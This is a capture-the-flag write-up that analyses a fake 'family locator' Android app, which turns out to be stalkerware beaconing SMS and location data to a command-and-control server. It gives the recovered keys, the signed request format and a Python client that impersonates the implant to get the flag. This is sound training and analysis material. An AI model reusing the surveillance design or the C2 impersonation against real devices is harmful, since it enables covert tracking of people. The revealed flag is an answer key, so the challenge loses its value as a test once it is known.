# Guardian Angel

**Category:** Mobile · **Difficulty:** Hard · **Points:** 100 · **Author:** 0xCicada

A 17 KB APK for a "family locator": six classes, one config blob, one POST. `cfg.dat` decrypts with a key built from two arrays in the DEX, the request is signed with HMAC, and the C2 reply is AES-GCM with a second key. One request hands over the loot.

## Challenge

> A worried parent installed "Guardian Angel (Family Locator)" to keep an eye on the kids. It promises to keep the family safe, and it asks for an awful lot of permissions, and it keeps phoning home.
>
> We pulled the APK off the device. Work out what it's really doing, speak to its command-and-control server the way the app does, and recover what the operator is pulling off the phone.
>
> You get GuardianAngel.apk (decompile it, e.g. jadx). Press Start Instance to get your own live C2 endpoint (http://HOST:PORT). Make the C2 hand you the loot, then read it: the flag is inside.
>
> Flag Format: 0xV01D{...}

![The Guardian Angel challenge dialog](assets/guardian-angel/01-challenge.png)

Handout: `Guardian Angel.zip` with `GuardianAngel.apk` (16,922 bytes, SHA-256 `c20a7d2e52e9a69c602b745dd36f5f100b6f7ad923c6263a14ca871efb4dff6d`). The instance endpoint was `http://5.63.19.105:31102`.

## Solution

### The APK

The manifest declares `com.guardianangel.app` with `BootReceiver` (starts `SyncService` on `BOOT_COMPLETED`), `MainActivity` (shows "Your family is protected" and starts the service) and `SyncService`, plus eleven permissions: background and fine location, network state, foreground service, internet, call log, contacts, SMS read and receive, boot completed, record audio. The assets are `cfg.dat` (160 bytes) and `sample_sms.json` (three messages).

`classes.dex` has 185 strings and six classes: `Crypto`, `SmsCollector`, `LocationReporter`, `MainActivity`, `BootReceiver`, `SyncService`. Reading the Dalvik bytecode:

- `Crypto`: `aesCbcDecrypt` (first 16 bytes are the IV, `AES/CBC/PKCS5Padding`), `aesGcmDecrypt` (first 12 bytes are the IV, `AES/GCM/NoPadding`, 128-bit tag), `hmacSha256`, `hex`, `unhex`.
- `SmsCollector.count()` returns the length of `sample_sms.json`, which is 3.
- `LocationReporter.lastFix()` returns `"0.0000,0.0000"`.
- `SyncService.<clinit>` stores two 16-byte arrays `P1` and `P2`; `k1()` is `P1 XOR P2`.
- `SyncService.beacon()` reads `cfg.dat`, decrypts it with `k1`, builds the payload, signs it and POSTs it.

![the APK: beacon() decrypts cfg.dat, builds the payload and POSTs it](assets/guardian-angel/02-app.png)

### The config blob

`P1 = 1bb9e17e4c6a6f27bb423a0a70e1190e`, `P2 = 6eb1b041baeb763aa6cc8df97b57c0c4`, so `k1 = 7508513ff681191d1d8eb7f30bb6d9ca`. `cfg.dat` starts with IV `452699d6f3ddb8c4fb91d503c272d916`; AES-128-CBC with `k1` gives:

```json
{"path":"/api/v1/sync","aid":"GA-7749","k2":"d088e829069838a8f690a8b7a4bf10bc","auth":"HMAC_SHA256(k1, aid) hex, sent as X-Agent-Auth"}
```

`beacon()` then computes `X-Agent-Auth = hex(HMAC-SHA256(k1, aid))` = `d6a462264361560c2db50035fd2d476e14d3d500378add3d6e01167205f2a488`, and the body `{"aid":"GA-7749","sms":3,"loc":"0.0000,0.0000","ts":<currentTimeMillis>}`. The URL is the C2 base plus `/api/v1/sync`; the app's built-in base is `http://203.0.113.47:8080` (TEST-NET-3), the instance replaces it with its own endpoint. The headers are `Content-Type: application/json`, `X-Agent-Id: GA-7749`, `X-Agent-Auth`, `User-Agent: GuardianAngel/1.0`.

![cfg.dat under AES-CBC with k1, the signed request, and the GCM reply under k2](assets/guardian-angel/03-crypto.png)

### The one POST

The reply is `Base64.decode` then `aesGcmDecrypt(k2, ...)`: 12-byte IV, ciphertext, 16-byte tag. A small `sync.py` does exactly one POST with those headers and decrypts the reply; it was tested against a local mock C2 first, then run once against the instance.

![rendered transcript: sync.py POSTs once, the reply decrypts to the flag](assets/guardian-angel/04-run.png)

The response was 84 base64 characters, 62 bytes after decoding: IV `f085abcb68f051bf980a3799`, then 34 bytes of ciphertext and the 16-byte tag. AES-GCM with `k2` gives `0xV01D{mmahyqf78iecul3jvnokx7z0iq}`.

### The script

```python
BASE = sys.argv[1] if len(sys.argv) > 1 else "http://5.63.19.105:31102"
K1 = bytes.fromhex("7508513ff681191d1d8eb7f30bb6d9ca")
K2 = bytes.fromhex("d088e829069838a8f690a8b7a4bf10bc")
AID = "GA-7749"

auth = hmac.new(K1, AID.encode(), hashlib.sha256).hexdigest()
body = json.dumps({
    "aid": AID,
    "sms": 3,
    "loc": "0.0000,0.0000",
    "ts": int(time.time() * 1000),
}, separators=(",", ":")).encode()
req = urllib.request.Request(BASE + "/api/v1/sync", data=body, method="POST")
req.add_header("Content-Type", "application/json")
req.add_header("X-Agent-Id", AID)
req.add_header("X-Agent-Auth", auth)
req.add_header("User-Agent", "GuardianAngel/1.0")
r = urllib.request.urlopen(req, timeout=15)
raw = base64.b64decode(r.read())
iv, ct = raw[:12], raw[12:]
pt = AESGCM(K2).decrypt(iv, ct, None)
```

![sync.py: one POST to the C2, annotated](assets/guardian-angel/05-script.png)

## Flag

```
0xV01D{mmahyqf78iecul3jvnokx7z0iq}
```
